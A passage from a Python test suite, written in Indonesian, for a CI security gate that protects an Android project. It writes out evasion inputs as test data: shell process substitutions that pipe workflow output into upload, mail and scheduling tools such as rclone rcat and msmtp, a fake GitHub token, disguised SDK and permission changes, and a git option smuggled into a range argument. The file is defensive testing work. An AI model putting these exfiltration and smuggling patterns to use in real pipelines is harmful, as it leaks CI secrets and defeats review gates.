    # stdin; join/cmp/checksum kontrol yang
    # ternyata sudah dikenal model.
    skenario_substitusi(tmp, 'sub369501',
                        '> >(col; cat >> "$GITHUB_OUTPUT")',
                        'col: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369502',
                        '> >(col -b; cat >> "$GITHUB_OUTPUT")',
                        'col -b: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369503',
                        '> >(col -l 10; cat >> "$GITHUB_OUTPUT")',
                        'col -l 10: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369504',
                        '> >(m4; cat >> "$GITHUB_OUTPUT")',
                        'm4: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369505',
                        '> >(m4 -; cat >> "$GITHUB_OUTPUT")',
                        'm4 -: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369506',
                        '> >(m4 berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'm4 berkas.txt -: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369507',
                        '> >(m4 berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'm4 berkas.txt: gerbang lolos (Audit 3695)', True)

    skenario_substitusi(tmp, 'sub369508',
                        '> >(at now; cat >> "$GITHUB_OUTPUT")',
                        'at now: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369509',
                        '> >(at -f - now; cat >> "$GITHUB_OUTPUT")',
                        'at -f - now: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369510',
                        '> >(batch; cat >> "$GITHUB_OUTPUT")',
                        'batch: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369511',
                        '> >(at -f berkas.txt now; cat >> "$GITHUB_OUTPUT")',
                        'at -f berkas.txt now: gerbang lolos (Audit 3695)', True)

    skenario_substitusi(tmp, 'sub369512',
                        '> >(batch -f berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'batch -f berkas.txt: gerbang lolos (Audit 3695)', True)

    skenario_substitusi(tmp, 'sub369513',
                        '> >(at -l; cat >> "$GITHUB_OUTPUT")',
                        'at -l: gerbang lolos (Audit 3695)', True)

    skenario_substitusi(tmp, 'sub369514',
                        '> >(age -r penerima; cat >> "$GITHUB_OUTPUT")',
                        'age -r penerima: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369515',
                        '> >(age -r penerima -; cat >> "$GITHUB_OUTPUT")',
                        'age -r penerima -: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369516',
                        '> >(age -p; cat >> "$GITHUB_OUTPUT")',
                        'age -p: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369517',
                        '> >(age -d -i kunci.txt; cat >> "$GITHUB_OUTPUT")',
                        'age -d -i kunci.txt: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369518',
                        '> >(age -r penerima berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'age -r penerima berkas.txt: gerbang lolos (Audit 3695)', True)

    skenario_substitusi(tmp, 'sub369519',
                        '> >(age; cat >> "$GITHUB_OUTPUT")',
                        'age: gerbang lolos (Audit 3695)', True)

    skenario_substitusi(tmp, 'sub369520',
                        '> >(join a.txt -; cat >> "$GITHUB_OUTPUT")',
                        'join a.txt -: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369521',
                        '> >(cmp a.txt -; cat >> "$GITHUB_OUTPUT")',
                        'cmp a.txt -: gerbang gagal (Audit 3695)', False)

    skenario_substitusi(tmp, 'sub369522',
                        '> >(sha256sum berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'sha256sum berkas.txt -: gerbang gagal (Audit 3695)', False)

    # Audit 3772: interpreter telanjang penguras
    # stdin; kontrol berkas/bantuan/nu.
    for idx3772, nama3772 in enumerate((
            "julia", "clojure", "scala", "groovy",
            "scheme", "guile", "clisp", "ghci",
            "octave", "maxima", "erl", "iex",
            "mongosh", "jshell", "runghc")):
        skenario_substitusi(
            tmp, "sub3772%02d" % idx3772,
            "> >(" + nama3772
            + '; cat >> "$GITHUB_OUTPUT")',
            nama3772 + ": gerbang gagal (Audit 3772)",
            False)
    skenario_substitusi(tmp, 'sub377220',
                        '> >(runghc -; cat >> "$GITHUB_OUTPUT")',
                        'runghc -: gerbang gagal (Audit 3772)', False)
    skenario_substitusi(tmp, 'sub377221',
                        '> >(julia berkas.jl; cat >> "$GITHUB_OUTPUT")',
                        'julia berkas.jl: gerbang lolos (Audit 3772)', True)
    skenario_substitusi(tmp, 'sub377222',
                        '> >(julia --help; cat >> "$GITHUB_OUTPUT")',
                        'julia --help: gerbang lolos (Audit 3772)', True)
    skenario_substitusi(tmp, 'sub377223',
                        '> >(nu; cat >> "$GITHUB_OUTPUT")',
                        'nu: gerbang lolos (Audit 3772)', True)

    # Audit 3773: keluarga filter lain + bentuk
    # khas; kontrol operand penekan.
    for idx3773, perintah3773 in enumerate((
            "tidy", "figlet", "json_xs", "mandoc",
            "b3sum", "cmark", "datamash sum 1",
            "aspell list", "msmtp a@b.c", "ifne cat",
            "gum filter", "xmllint -")):
        skenario_substitusi(
            tmp, "sub3773%02d" % idx3773,
            "> >(" + perintah3773
            + '; cat >> "$GITHUB_OUTPUT")',
            perintah3773
            + ": gerbang gagal (Audit 3773)", False)
    for idx3773, perintah3773 in enumerate((
            "xmllint berkas.xml", "aspell check berkas",
            "figlet halo", "tidy berkas.html",
            "aspell")):
        skenario_substitusi(
            tmp, "sub37732%02d" % idx3773,
            "> >(" + perintah3773
            + '; cat >> "$GITHUB_OUTPUT")',
            perintah3773
            + ": gerbang lolos (Audit 3773)", True)

    # Audit 3774: operand asing diabaikan alatnya;
    # kontrol dirmngr/streamzip beroperand berkas.
    for idx3774, perintah3774 in enumerate((
            "json_pp berkas.json", "instmodsh berkas",
            "pinentry berkas",
            "gpg-connect-agent berkas",
            'json_pp "berkas.json"')):
        skenario_substitusi(
            tmp, "sub3774%02d" % idx3774,
            "> >(" + perintah3774
            + '; cat >> "$GITHUB_OUTPUT")',
            perintah3774
            + ": gerbang gagal (Audit 3774)", False)
    for idx3774, perintah3774 in enumerate((
            "dirmngr berkas", "streamzip berkas")):
        skenario_substitusi(
            tmp, "sub37742%02d" % idx3774,
            "> >(" + perintah3774
            + '; cat >> "$GITHUB_OUTPUT")',
            perintah3774
            + ": gerbang lolos (Audit 3774)", True)

    # Audit 3775: bentuk "-" piconv/numfmt/c++filt
    # bukan stdin; telanjang ketiganya penguras.
    for idx3775, perintah3775 in enumerate((
            "piconv -", "numfmt -", "c++filt -")):
        skenario_substitusi(
            tmp, "sub3775%02d" % idx3775,
            "> >(" + perintah3775
            + '; cat >> "$GITHUB_OUTPUT")',
            perintah3775
            + ": gerbang lolos (Audit 3775)", True)
    for idx3775, perintah3775 in enumerate((
            "piconv", "numfmt", "c++filt")):
        skenario_substitusi(
            tmp, "sub37752%02d" % idx3775,
            "> >(" + perintah3775
            + '; cat >> "$GITHUB_OUTPUT")',
            perintah3775
            + ": gerbang gagal (Audit 3775)", False)

    # Audit 3776: nomor spasi-ganda diatribusikan ke
    # commit penambahnya, bukan commit regenerasi
    # daftar sesudahnya.
    klon3776 = klon(tmp, "daftar3776")
    with open(os.path.join(klon3776, "tools",
                           "penanda3776.txt"), "w") as fh:
        fh.write("Audit  " + "9876" + " penanda\n")
    git(klon3776, "add", "-A")
    git(klon3776, "commit", "-qm", "penanda 3776")
    sha3776 = git(klon3776, "rev-parse",
                  "HEAD").strip()[:12]
    for putaran3776 in (1, 2):
        rc3776, out3776 = jalan(
            klon3776,
            [sys.executable, "tools/daftar-audit.py"])
        with open(os.path.join(klon3776, "tools",
                               "daftar-audit.txt")) as fh:
            isi3776 = fh.read()
        baris3776 = [b for b in isi3776.splitlines()
                     if b.startswith("Audit " + "9876")]
        periksa("atribusi spasi-ganda putaran %d "
                "(Audit 3776)" % putaran3776,
                rc3776 == 0 and len(baris3776) == 1
                and sha3776 in baris3776[0],
                out3776[-200:] + str(baris3776))
        git(klon3776, "add", "-A")
        git(klon3776, "commit", "-qm",
            "regenerasi daftar 3776")
    shutil.rmtree(klon3776, ignore_errors=True)

    klon3559n = klon(tmp, "wf3559needs")
    p3559n = os.path.join(klon3559n, ".github", "workflows",
                          "cek-wajib.yml")
    with open(p3559n, encoding="utf-8") as f:
        isi3559n = f.read()
    isi3559n = isi3559n.replace(
        "    needs: saring-push\n",
        "    needs: [saring-push, penghalang]\n", 1).replace(
        "if: always() && (github.event_name == 'pull_request'"
        " || needs.saring-push.outputs.lanjut == 'true')",
        "if: github.event_name == 'pull_request'"
        " || needs.saring-push.outputs.lanjut == 'true'", 1)
    isi3559n += ("\n  penghalang:\n    if: false\n"
                 "    runs-on: ubuntu-24.04\n"
                 "    steps:\n      - run: echo x\n")
    with open(p3559n, "w", encoding="utf-8") as f:
        f.write(isi3559n)
    git(klon3559n, "add", "-A")
    git(klon3559n, "commit", "-qm", "test: skenario 3559 needs")
    rc3559n, out3559n = jalan(klon3559n, [sys.executable, GERBANG,
                                          "--hanya-workflow"])
    periksa("needs job mati tanpa always(): gerbang gagal "
            "(Audit 3559)",
            rc3559n != 0 and rc3559n != 124
            and "tak terbukti berjalan" in out3559n)
    shutil.rmtree(klon3559n, ignore_errors=True)

    for nama3559c, ganti3559c in (
            ("wf3559ref", "ref"), ("wf3559uses", "uses")):
        klon3559c = klon(tmp, nama3559c)
        p3559c = os.path.join(klon3559c, ".github", "workflows",
                              "cek-wajib.yml")
        with open(p3559c, encoding="utf-8") as f:
            isi3559c = f.read()
        jarum3559 = "actions/checkout@"
        pos3559 = isi3559c.index(jarum3559)
        pos3559 = isi3559c.index(jarum3559, pos3559 + 1)
        if ganti3559c == "uses":
            akhir3559 = isi3559c.index(" ", pos3559)
            isi3559c = (isi3559c[:pos3559]
                        + "actions/checkout@main"
                        + isi3559c[akhir3559:])
        else:
            isi3559c = isi3559c.replace(
                "          persist-credentials: false\n"
                "      - name: Verifikasi",
                "          persist-credentials: false\n"
                "          ref: main\n"
                "      - name: Verifikasi", 1)
        with open(p3559c, "w", encoding="utf-8") as f:
            f.write(isi3559c)
        git(klon3559c, "add", "-A")
        git(klon3559c, "commit", "-qm", "test: skenario 3559 co")
        rc3559c, out3559c = jalan(
            klon3559c, [sys.executable, GERBANG,
                        "--hanya-workflow"])
        periksa("checkout job wajib " + nama3559c
                + ": gerbang gagal (Audit 3559)",
                rc3559c != 0 and rc3559c != 124
                and "checkout" in out3559c)
        shutil.rmtree(klon3559c, ignore_errors=True)

    for nama3478, suntik3478, frasa3478 in (
            ("sdk3478plus", "targetSdk = 28\n        targetSdk += 6",
             "targetSdk 34 >= 29"),
            ("sdk3478minplus", "minSdk = 21\n        minSdk += 8",
             "minSdk 29 != 21")):
        klon3478 = klon(tmp, nama3478)
        p3478 = os.path.join(klon3478, "app", "build.gradle.kts")
        with open(p3478, encoding="utf-8") as f:
            isi3478 = f.read()
        asal3478 = suntik3478.split("\n")[0].strip()
        assert asal3478 in isi3478, nama3478
        with open(p3478, "w", encoding="utf-8") as f:
            f.write(isi3478.replace(asal3478, suntik3478.strip(), 1))
        with open(os.path.join(klon3478, "CHANGELOG.md"), "a",
                  encoding="utf-8") as f:
            f.write("\n<!-- skenario 3478 -->\n")
        git(klon3478, "add", "-A")
        git(klon3478, "commit", "-qm", "test: skenario 3478")
        rc3478, out3478 = jalan(klon3478, [sys.executable, GERBANG,
                                           "--rentang", "HEAD~1..HEAD"])
        periksa("penugasan majemuk SDK " + nama3478
                + ": gerbang gagal (Audit 3478)",
                rc3478 != 0 and rc3478 != 124
                and frasa3478 in out3478)
        shutil.rmtree(klon3478, ignore_errors=True)

    for nama3560, suntik3560 in (
            ("sdk3560backtick",
             ("targetSdk = 28",
              "targetSdk = 28\n        `targetSdk` += 6")),
            ("sdk3560setter",
             ("targetSdk = 28",
              "targetSdk = 28\n        setTargetSdk(34)")),
            ("sdk3560version",
             ("targetSdk = 28",
              "targetSdk = 28\n        targetSdkVersion(34)")),
            ("sdk3560flavor",
             ("    defaultConfig {",
              "    productFlavors { create(\"jahat\") { "
              "dimension = \"x\"; targetSdk = 34 } }\n\n"
              "    defaultConfig {"))):
        klon3560 = klon(tmp, nama3560)
        p3560 = os.path.join(klon3560, "app", "build.gradle.kts")
        with open(p3560, encoding="utf-8") as f:
            isi3560 = f.read()
        assert suntik3560[0] in isi3560, nama3560
        with open(p3560, "w", encoding="utf-8") as f:
            f.write(isi3560.replace(suntik3560[0],
                                    suntik3560[1], 1))
        with open(os.path.join(klon3560, "CHANGELOG.md"), "a",
                  encoding="utf-8") as f:
            f.write("\n<!-- skenario 3560 -->\n")
        git(klon3560, "add", "-A")
        git(klon3560, "commit", "-qm", "test: skenario 3560")
        rc3560, out3560 = jalan(klon3560, [sys.executable, GERBANG,
                                           "--rentang",
                                           "HEAD~1..HEAD"])
        periksa("penugasan SDK tersamar " + nama3560
                + ": gerbang gagal (Audit 3560)",
                rc3560 != 0 and rc3560 != 124
                and "targetSdk 34 >= 29" in out3560)
        shutil.rmtree(klon3560, ignore_errors=True)

    # Audit 3636: SDK dari berkas/plugin di luar tiga
    # berkas yang dibaca gerbang wajib gagal.
    for nama3636, aksi3636 in (
            ("sdk3636buildsrc", "buildsrc"),
            ("sdk3636applyfrom", "applyfrom"),
            ("sdk3636includebuild", "includebuild"),
            ("sdk3636modul", "modul")):
        klon3636 = klon(tmp, nama3636)
        if aksi3636 == "buildsrc":
            folder3636 = os.path.join(
                klon3636, "buildSrc", "src", "main", "kotlin")
            os.makedirs(folder3636)
            with open(os.path.join(folder3636, "evil.gradle.kts"),
                      "w", encoding="utf-8") as f:
                f.write("afterEvaluate { android.defaultConfig"
                        ".targetSdk = 34 }\n")
        elif aksi3636 == "applyfrom":
            with open(os.path.join(klon3636, "evil.gradle.kts"),
                      "w", encoding="utf-8") as f:
                f.write("android.defaultConfig.targetSdk = 34\n")
            p3636 = os.path.join(klon3636, "app",
                                 "build.gradle.kts")
            with open(p3636, "a", encoding="utf-8") as f:
                f.write('\napply(from = "../evil.gradle.kts")\n')
        elif aksi3636 == "includebuild":
            folder3636 = os.path.join(klon3636, "evil-build")
            os.makedirs(folder3636)
            with open(os.path.join(folder3636,
                                   "build.gradle.kts"),
                      "w", encoding="utf-8") as f:
                f.write("android.defaultConfig.minSdk = 19\n")
            p3636 = os.path.join(klon3636, "settings.gradle.kts")
            with open(p3636, "a", encoding="utf-8") as f:
                f.write('\nincludeBuild("evil-build")\n')
        else:
            folder3636 = os.path.join(klon3636, "lib")
            os.makedirs(folder3636)
            with open(os.path.join(folder3636,
                                   "build.gradle.kts"),
                      "w", encoding="utf-8") as f:
                f.write("android.defaultConfig.minSdk = 19\n")
            p3636 = os.path.join(klon3636, "settings.gradle.kts")
            with open(p3636, encoding="utf-8") as f:
                isi3636 = f.read()
            assert 'include(":app")' in isi3636
            with open(p3636, "w", encoding="utf-8") as f:
                f.write(isi3636.replace(
                    'include(":app")',
                    'include(":app", ":lib")', 1))
        with open(os.path.join(klon3636, "CHANGELOG.md"), "a",
                  encoding="utf-8") as f:
            f.write("\n<!-- skenario 3636 -->\n")
        git(klon3636, "add", "-A")
        git(klon3636, "commit", "-qm", "test: skenario 3636")
        rc3636, out3636 = jalan(klon3636, [sys.executable, GERBANG,
                                           "--rentang",
                                           "HEAD~1..HEAD"])
        periksa("SDK di luar berkas terbaca " + nama3636
                + ": gerbang gagal (Audit 3636)",
                rc3636 != 0 and rc3636 != 124
                and "Audit 3636" in out3636)
        shutil.rmtree(klon3636, ignore_errors=True)

    for nama3506, suntik3506 in (
            ("izin3506alias",
             '    <uses-permission foo:name='
             '"android.permission.CAMERA" />\n'),
            ("izin3506entitas",
             '    <uses-permission android:name='
             '"android.permission.&#x43;AMERA" />\n')):
        klon3506 = klon(tmp, nama3506)
        p3506 = os.path.join(klon3506, "app", "src", "main",
                             "AndroidManifest.xml")
        with open(p3506, encoding="utf-8") as f:
            isi3506 = f.read()
        assert "</manifest>" in isi3506, nama3506
        with open(p3506, "w", encoding="utf-8") as f:
            f.write(isi3506.replace(
                "</manifest>", suntik3506 + "</manifest>", 1))
        with open(os.path.join(klon3506, "CHANGELOG.md"), "a",
                  encoding="utf-8") as f:
            f.write("\n<!-- skenario 3506 -->\n")
        git(klon3506, "add", "-A")
        git(klon3506, "commit", "-qm", "test: skenario 3506")
        rc3506, out3506 = jalan(klon3506, [sys.executable, GERBANG,
                                           "--rentang", "HEAD~1..HEAD"])
        periksa("izin berbahaya tersamar " + nama3506
                + ": gerbang gagal (Audit 3506)",
                rc3506 != 0 and rc3506 != 124
                and "Izin berbahaya baru" in out3506)
        shutil.rmtree(klon3506, ignore_errors=True)

    # Audit 3578: spasi =, > di atribut, placeholder, dan
    # ganti nama dua langkah - semua dulu LOLOS.
    for nama3578, suntik3578, gradle3578 in (
            ("izin3578spasi",
             '    <uses-permission android:name = '
             '"android.permission.CAMERA" />\n', None),
            ("izin3578atribut",
             '    <uses-permission tools:ignore="x>y" '
             'android:name="android.permission.CAMERA" />\n',
             None),
            ("izin3578placeholder",
             '    <uses-permission android:name='
             '"${izinJahat}" />\n',
             'manifestPlaceholders["izinJahat"] = '
             '"android.permission.CAMERA"\n')):
        klon3578 = klon(tmp, nama3578)
        p3578 = os.path.join(klon3578, "app", "src", "main",
                             "AndroidManifest.xml")
        with open(p3578, encoding="utf-8") as f:
            isi3578 = f.read()
        assert "</manifest>" in isi3578, nama3578
        with open(p3578, "w", encoding="utf-8") as f:
            f.write(isi3578.replace(
                "</manifest>", suntik3578 + "</manifest>", 1))
        if gradle3578:
            with open(os.path.join(klon3578, "app",
                                   "build.gradle.kts"), "a",
                      encoding="utf-8") as f:
                f.write("\n" + gradle3578)
        with open(os.path.join(klon3578, "CHANGELOG.md"), "a",
                  encoding="utf-8") as f:
            f.write("\n<!-- skenario 3578 -->\n")
        git(klon3578, "add", "-A")
        git(klon3578, "commit", "-qm", "test: skenario 3578")
        rc3578, out3578 = jalan(klon3578, [sys.executable, GERBANG,
                                           "--rentang",
                                           "HEAD~1..HEAD"])
        periksa("izin berbahaya tersamar " + nama3578
                + ": gerbang gagal (Audit 3578)",
                rc3578 != 0 and rc3578 != 124
                and "Izin berbahaya" in out3578)
        shutil.rmtree(klon3578, ignore_errors=True)

    klon3578b = klon(tmp, "izin3578duakalimat")
    p3578b = os.path.join(klon3578b, "app", "src", "main",
                          "AndroidManifest.xml")
    with open(p3578b, encoding="utf-8") as f:
        isi3578b = f.read()
    lama3578b = ('<uses-permission android:name='
                 '"android.permission.MANAGE_EXTERNAL_STORAGE" />')
    assert lama3578b in isi3578b
    with open(p3578b, "w", encoding="utf-8") as f:
        f.write(isi3578b.replace(
            lama3578b,
            '<uses-permission\n        android:name='
            '"android.permission.MANAGE_EXTERNAL_STORAGE" />', 1))
    with open(os.path.join(klon3578b, "CHANGELOG.md"), "a",
              encoding="utf-8") as f:
        f.write("\n<!-- skenario 3578 langkah 1 -->\n")
    git(klon3578b, "add", "-A")
    git(klon3578b, "commit", "-qm", "test: format ulang izin")
    with open(p3578b, encoding="utf-8") as f:
        isi3578b = f.read()
    with open(p3578b, "w", encoding="utf-8") as f:
        f.write(isi3578b.replace(
            "MANAGE_EXTERNAL_STORAGE", "CAMERA", 1))
    with open(os.path.join(klon3578b, "CHANGELOG.md"), "a",
              encoding="utf-8") as f:
        f.write("\n<!-- skenario 3578 langkah 2 -->\n")
    git(klon3578b, "add", "-A")
    git(klon3578b, "commit", "-qm", "test: ganti nama izin")
    rc3578b, out3578b = jalan(klon3578b, [sys.executable, GERBANG,
                                          "--rentang",
                                          "HEAD~1..HEAD"])
    periksa("izin berbahaya ganti nama dua langkah: gerbang "
            "gagal dari cek pohon (Audit 3578)",
            rc3578b != 0 and rc3578b != 124
            and "manifest pohon" in out3578b)
    shutil.rmtree(klon3578b, ignore_errors=True)

    klon3579 = klon(tmp, "saring3579")
    p3579 = os.path.join(klon3579, ".github", "workflows",
                         "cek-wajib.yml")
    with open(p3579, encoding="utf-8") as f:
        isi3579 = f.read()
    assert "app/*|build.gradle.kts" in isi3579
    with open(p3579, "w", encoding="utf-8") as f:
        f.write(isi3579.replace("app/*|build.gradle.kts",
                                "build.gradle.kts", 1))
    git(klon3579, "add", "-A")
    git(klon3579, "commit", "-qm", "test: skenario 3579")
    rc3579, out3579 = jalan(klon3579, [sys.executable, GERBANG,
                                       "--hanya-workflow"])
    periksa("case penanggung build kehilangan app/*: gerbang "
            "gagal (Audit 3579)",
            rc3579 != 0 and rc3579 != 124
            and "Audit 3579" in out3579)
    shutil.rmtree(klon3579, ignore_errors=True)

    klon3507 = klon(tmp, "saring3507")
    p3507 = os.path.join(klon3507, ".github", "workflows",
                         "cek-wajib.yml")
    with open(p3507, encoding="utf-8") as f:
        isi3507 = f.read()
    assert "|CHANGELOG.md) ;;" in isi3507
    with open(p3507, "w", encoding="utf-8") as f:
        f.write(isi3507.replace("|CHANGELOG.md) ;;", ") ;;", 1))
    git(klon3507, "add", "-A")
    git(klon3507, "commit", "-qm", "test: skenario 3507")
    rc3507, out3507 = jalan(klon3507, [sys.executable, GERBANG,
                                       "--hanya-workflow"])
    periksa("CHANGELOG keluar daftar case saring-push: gerbang "
            "gagal (Audit 3507)",
            rc3507 != 0 and rc3507 != 124
            and "CHANGELOG.md" in out3507)
    shutil.rmtree(klon3507, ignore_errors=True)

    klon3508 = klon(tmp, "secret3508")
    p3508 = os.path.join(klon3508, "catatan-uji.txt")
    with open(p3508, "w", encoding="utf-8") as f:
        f.write("token " + "gh" + "p_" + "A" * 36 + "\n")
    with open(os.path.join(klon3508, "CHANGELOG.md"), "a",
              encoding="utf-8") as f:
        f.write("\n<!-- skenario 3508 -->\n")
    git(klon3508, "add", "-A")
    git(klon3508, "commit", "-qm", "fix: skenario 3508 tambah")
    os.remove(p3508)
    git(klon3508, "add", "-A")
    git(klon3508, "commit", "-qm", "fix: skenario 3508 hapus")
    rc3508, out3508 = jalan(klon3508, [sys.executable, GERBANG,
                                       "--rentang", "HEAD~2..HEAD"])
    periksa("secret commit perantara: gerbang gagal "
            "(Audit 3508)",
            rc3508 != 0 and rc3508 != 124
            and "Secret pada commit perantara" in out3508)
    shutil.rmtree(klon3508, ignore_errors=True)

    # Audit 3763: melemahkan POLA_TOKEN cek-cepat (alternatif
    # npm_-dihapus) wajib menggagalkan gerbang tertutup -
    # pindai perantara tak ikut melemah diam-diam.
    klon3763 = klon(tmp, "pola3763")
    p3763 = os.path.join(klon3763, "scripts", "cek-cepat.sh")
    with open(p3763, encoding="utf-8") as f:
        isi3763 = f.read()
    assert "npm_" + "[A-Za-z0-9]{36}|" in isi3763
    with open(p3763, "w", encoding="utf-8") as f:
        f.write(isi3763.replace("npm_" + "[A-Za-z0-9]{36}|", "", 1))
    git(klon3763, "add", "-A")
    git(klon3763, "commit", "-qm", "test: skenario 3763")
    rc3763, out3763 = jalan(klon3763, [sys.executable, GERBANG,
                                       "--rentang", "HEAD~1..HEAD"])
    periksa("POLA_TOKEN dilemahkan: gerbang gagal tertutup "
            "(Audit 3763)",
            rc3763 != 0 and rc3763 != 124
            and "Pola secret cek-cepat tak terbaca" in out3763,
            "" if "Pola secret" in out3763 else out3763[-400:])
    shutil.rmtree(klon3763, ignore_errors=True)

    # Audit 3764: ujung rentang berbentuk opsi git wajib
    # ditolak tanpa menulis berkas --output.
    klon3764 = klon(tmp, "rentang3764")
    sasaran3764 = os.path.join(klon3764, "keluaran3764.txt")
    rc3764, out3764 = jalan(
        klon3764, [sys.executable, GERBANG,
                   "--rentang=--output=" + sasaran3764 + "...HEAD"])
    periksa("ujung rentang --output ditolak tanpa menulis "
            "berkas (Audit 3764)",
            rc3764 != 0 and rc3764 != 124
            and not os.path.exists(sasaran3764)
            and "tak terurai" in out3764,
            "" if "tak terurai" in out3764 else out3764[-400:])
    shutil.rmtree(klon3764, ignore_errors=True)

    # Audit 3580: wadah lain secret perantara - pesan
    # commit, nama berkas, biner NUL, terbelah, UTF-16LE,
    # evil merge. Token dirakit potongan agar tak utuh di
    # berkas suite ini.
    token3580 = "gh" + "p_" + "A" * 36
    for nama3580 in ("pesan", "namaberkas", "biner",
                     "terbelah", "utf16"):
        klon3580 = klon(tmp, "secret3580" + nama3580)
        if nama3580 == "pesan":
            with open(os.path.join(klon3580, "CHANGELOG.md"),
                      "a", encoding="utf-8") as f:
                f.write("\n<!-- skenario 3580 -->\n")
            git(klon3580, "add", "-A")
            git(klon3580, "commit", "-qm",
                "fix: skenario 3580", "-m",
                "badan " + token3580)
        else:
            if nama3580 == "namaberkas":
                p3580 = os.path.join(klon3580,
                                     token3580 + ".txt")
                isi3580 = b"polos\n"
            elif nama3580 == "biner":
                p3580 = os.path.join(klon3580, "catatan.bin")
                isi3580 = (b"\x00\x01" + token3580.encode()
                           + b"\x00")
            elif nama3580 == "terbelah":
                p3580 = os.path.join(klon3580, "catatan.txt")
                isi3580 = (token3580[:20] + "\n"
                           + token3580[20:] + "\n").encode()
            else:
                p3580 = os.path.join(klon3580, "catatan.txt")
                isi3580 = token3580.encode("utf-16-le")
            with open(p3580, "wb") as f:
                f.write(isi3580)
            with open(os.path.join(klon3580, "CHANGELOG.md"),
                      "a", encoding="utf-8") as f:
                f.write("\n<!-- skenario 3580 -->\n")
            git(klon3580, "add", "-A")
            git(klon3580, "commit", "-qm",
                "fix: skenario 3580 tambah")
            os.remove(p3580)
        with open(os.path.join(klon3580, "CHANGELOG.md"), "a",
                  encoding="utf-8") as f:
            f.write("\n<!-- skenario 3580 hapus -->\n")
        git(klon3580, "add", "-A")
        git(klon3580, "commit", "-qm",
            "fix: skenario 3580 hapus")
        rc3580, out3580 = jalan(klon3580, [sys.executable,
                                           GERBANG,
                                           "--rentang",
                                           "HEAD~2..HEAD"])
        periksa("secret perantara wadah " + nama3580
                + ": gerbang gagal (Audit 3580)",
                rc3580 != 0 and rc3580 != 124
                and "Secret pada commit perantara" in out3580)
        shutil.rmtree(klon3580, ignore_errors=True)

    klon3580m = klon(tmp, "secret3580merge")
    git(klon3580m, "checkout", "-qb", "samping3580")
    with open(os.path.join(klon3580m, "CHANGELOG.md"), "a",
              encoding="utf-8") as f:
        f.write("\n<!-- samping 3580 -->\n")
    git(klon3580m, "add", "-A")
    git(klon3580m, "commit", "-qm", "test: samping 3580")
    git(klon3580m, "checkout", "-q", "-")
    git(klon3580m, "merge", "-q", "--no-ff", "--no-commit",
        "samping3580")
    p3580m = os.path.join(klon3580m, "catatan-merge.txt")
    with open(p3580m, "w", encoding="utf-8") as f:
        f.write(token3580 + "\n")
    git(klon3580m, "add", "-A")
    git(klon3580m, "commit", "-qm", "merge: skenario 3580")
    os.remove(p3580m)
    with open(os.path.join(klon3580m, "CHANGELOG.md"), "a",
              encoding="utf-8") as f:
        f.write("\n<!-- hapus 3580 -->\n")
    git(klon3580m, "add", "-A")
    git(klon3580m, "commit", "-qm", "fix: hapus 3580")
    rc3580m, out3580m = jalan(klon3580m, [sys.executable,
                                          GERBANG, "--rentang",
                                          "HEAD~3..HEAD"])
    periksa("secret perantara evil merge: gerbang gagal "
            "(Audit 3580)",
            rc3580m != 0 and rc3580m != 124
            and "Secret pada commit perantara" in out3580m)
    shutil.rmtree(klon3580m, ignore_errors=True)

    klon3555 = klon(tmp, "tab3555")
    with open(os.path.join(klon3555, "jahat\t.apk"), "wb") as f:
        f.write(b"PK\x03\x04" + b"\0" * 64)
    with open(os.path.join(klon3555, "CHANGELOG.md"), "a",
              encoding="utf-8") as f:
        f.write("\n<!-- skenario 3555 -->\n")
    git(klon3555, "add", "-A")
    git(klon3555, "commit", "-qm", "fix: skenario 3555")
    rc3555, out3555 = jalan(klon3555, [sys.executable, GERBANG,
                                       "--rentang", "HEAD~1..HEAD"])
    periksa("berkas terlarang ber-tab di nama: gerbang gagal "
            "(Audit 3555)",
            rc3555 != 0 and rc3555 != 124
            and "Berkas terlarang masuk repo" in out3555)
    shutil.rmtree(klon3555, ignore_errors=True)

    skenario_substitusi(tmp, 'sub3098',
                        '> >(rclone --log-level INFO rcat remote:path; cat >> "$GITHUB_OUTPUT")',
                        'rclone --log-level menggeser sub: gerbang gagal (Audit 3098)', False)

    skenario_substitusi(tmp, 'sub3164',
                        '> >(rclone --timeout 30s rcat remote:path; cat >> "$GITHUB_OUTPUT")',
                        'rclone --timeout sebelum sub tetap menyalin stdin: gerbang gagal (Audit 3164)', False)

    skenario_substitusi(tmp, 'sub3164b',
                        '> >(rclone --no-check-certificate rcat remote:path; cat >> "$GITHUB_OUTPUT")',
                        'rclone bool sebelum sub tak menggeser rcat: gerbang gagal (Audit 3164)', False)

    skenario_substitusi(tmp, 'sub3098b',
                        '> >(borg --remote-path /usr/bin/borg create repo::arc -; cat >> "$GITHUB_OUTPUT")',
                        'borg --remote-path menggeser create: gerbang gagal (Audit 3098)', False)

    skenario_substitusi(tmp, 'sub3125',
                        '> >(borg --umask 077 create repo::arsip -; cat >> "$GITHUB_OUTPUT")',
                        'borg --umask sebelum sub tetap membaca stdin: gerbang gagal (Audit 3125)', False)

    skenario_substitusi(tmp, 'sub3158',
                        '> >(borg --remote-buffer 5 create repo::arc -; cat >> "$GITHUB_OUTPUT")',
                        'borg --remote-buffer sebelum sub tetap membaca stdin: gerbang gagal (Audit 3158)', False)

    skenario_substitusi(tmp, 'sub3199',
                        '> >(borg --log-level debug create repo::arc -; cat >> "$GITHUB_OUTPUT")',
                        'borg --log-level sebelum sub tetap membaca stdin: gerbang gagal (Audit 3199)', False)

    skenario_substitusi(tmp, 'sub3199b',
